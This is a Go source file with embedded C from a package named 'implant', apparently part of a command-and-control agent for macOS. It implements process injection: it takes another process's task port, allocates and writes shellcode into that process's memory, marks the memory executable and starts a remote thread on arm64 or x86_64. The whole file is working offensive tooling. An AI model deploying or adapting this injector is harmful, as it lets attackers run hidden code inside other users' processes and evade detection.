//go:build darwin
// +build darwin

package implant















/*
#cgo LDFLAGS: -framework Foundation

#include <mach/mach.h>
#include <mach/mach_vm.h>
#include <libproc.h>
#include <string.h>

static kern_return_t rin_task_for_pid(int pid, mach_port_t *task) {
    return task_for_pid(mach_task_self(), pid, task);
}

static kern_return_t rin_remote_alloc(mach_port_t task,
    uint64_t *addr, uint64_t size) {
    return mach_vm_allocate(task, (mach_vm_address_t *)addr,
        (mach_vm_size_t)size, VM_FLAGS_ANYWHERE);
}

static kern_return_t rin_remote_write(mach_port_t task,
    uint64_t addr, const void *data, uint64_t len) {
    return mach_vm_write(task, (mach_vm_address_t)addr,
        (vm_offset_t)data, (mach_msg_type_number_t)len);
}

static kern_return_t rin_remote_protect(mach_port_t task,
    uint64_t addr, uint64_t size, int prot) {
    return mach_vm_protect(task, (mach_vm_address_t)addr,
        (mach_vm_size_t)size, FALSE, (int)prot);
}

#ifdef __arm64__
#include <mach/arm/thread_status.h>
static kern_return_t rin_remote_thread(mach_port_t task,
    uint64_t entry, uint64_t lr, uint64_t sp, thread_t *thread) {
    arm_thread_state64_t state;
    memset(&state, 0, sizeof(state));
    state.__pc = entry;
    state.__lr = lr;
    state.__sp = sp;
    state.__fp = sp;
    return thread_create_running(task, ARM_THREAD_STATE64,
        (thread_state_t)&state, ARM_THREAD_STATE64_COUNT, thread);
}
#else
#include <mach/i386/thread_status.h>
static kern_return_t rin_remote_thread(mach_port_t task,
    uint64_t entry, uint64_t lr, uint64_t sp, thread_t *thread) {
    x86_thread_state64_t state;
    memset(&state, 0, sizeof(state));
    state.__rip = entry;
    state.__rsp = sp;
    (void)lr;
    return thread_create_running(task, x86_THREAD_STATE64,
        (thread_state_t)&state, x86_THREAD_STATE64_COUNT, thread);
}
#endif

static int rin_pid_path(int pid, char *buf, int buflen) {
    return proc_pidpath(pid, buf, (uint32_t)buflen);
}
*/
import "C"

import (
	"fmt"
	"runtime"
	"unsafe"
)

const (
	rinjectDarwinStackPages = 16
	rinjectDarwinPageAlign  = 0x4000
)



func rinjectExitStubDarwin() []byte {
	if runtime.GOARCH == "arm64" {
		return []byte{
			0x00, 0x00, 0x80, 0xd2,
			0x30, 0x00, 0x80, 0xd2,
			0x01, 0x00, 0x00, 0xd4,
		}
	}
	return []byte{
		0x31, 0xff,
		0xb8, 0x01, 0x00, 0x00, 0x20,
		0x0f, 0x05,
	}
}

func rinjectInject(pid int, sc []byte) (string, error) {

	var pathBuf [4096]C.char
	targetPath := ""
	if n := C.rin_pid_path(C.int(pid), &pathBuf[0], C.int(len(pathBuf))); n > 0 {
		targetPath = C.GoString(&pathBuf[0])
	}
	if arch := targetArchOfPath(targetPath); arch != "" && arch != runtime.GOARCH {
		return "", fmt.Errorf(
			"rinject: target arch %q does not match agent arch %q; rebuild the shellcode for the target",
			arch, runtime.GOARCH)
	}


	var task C.mach_port_t
	if kr := C.rin_task_for_pid(C.int(pid), &task); kr != C.KERN_SUCCESS {
		return "", fmt.Errorf(
			"rinject: task_for_pid failed (kr=%d): needs same-uid/root and a non-platform, permissively-signed target",
			kr)
	}


	stub := rinjectExitStubDarwin()
	code := make([]byte, 0, len(sc)+len(stub))
	code = append(code, sc...)
	code = append(code, stub...)
	codeSize := (uint64(len(code)) + rinjectDarwinPageAlign - 1) &^ (rinjectDarwinPageAlign - 1)

	var remoteCode C.uint64_t
	if kr := C.rin_remote_alloc(task, &remoteCode, C.uint64_t(codeSize)); kr != C.KERN_SUCCESS {
		return "", fmt.Errorf("rinject: remote alloc code (kr=%d)", kr)
	}
	stubAddr := uint64(remoteCode) + uint64(len(sc))


	stackSize := uint64(rinjectDarwinStackPages) * 0x1000
	var remoteStack C.uint64_t
	if kr := C.rin_remote_alloc(task, &remoteStack, C.uint64_t(stackSize)); kr != C.KERN_SUCCESS {
		return "", fmt.Errorf("rinject: remote alloc stack (kr=%d)", kr)
	}
	stackTop := uint64(remoteStack) + stackSize - 0x100


	if kr := C.rin_remote_write(task, remoteCode, unsafe.Pointer(&code[0]), C.uint64_t(len(code))); kr != C.KERN_SUCCESS {
		return "", fmt.Errorf("rinject: remote write (kr=%d)", kr)
	}
	if kr := C.rin_remote_protect(task, remoteCode, C.uint64_t(codeSize), 5); kr != C.KERN_SUCCESS {
		return "", fmt.Errorf("rinject: remote protect RX (kr=%d)", kr)
	}


	var thread C.thread_t
	if kr := C.rin_remote_thread(task, remoteCode, C.uint64_t(stubAddr), C.uint64_t(stackTop), &thread); kr != C.KERN_SUCCESS {
		return "", fmt.Errorf("rinject: thread_create_running (kr=%d)", kr)
	}
	return "", nil
}
